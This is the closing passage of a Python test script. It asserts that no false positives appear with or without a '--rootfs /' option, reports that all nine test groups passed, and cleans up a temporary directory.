        _assert(len(fp_with_rootfs) == 0, f"Unexpected FP with --rootfs /: {fp_with_rootfs}")
        _assert(len(fp_no_rootfs) == 0, f"Unexpected FP without --rootfs: {fp_no_rootfs}")
        passed += 1
        print(f"\nALL {passed}/9 TEST GROUPS PASSED!")
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


if __name__ == "__main__":
    run_all_tests()
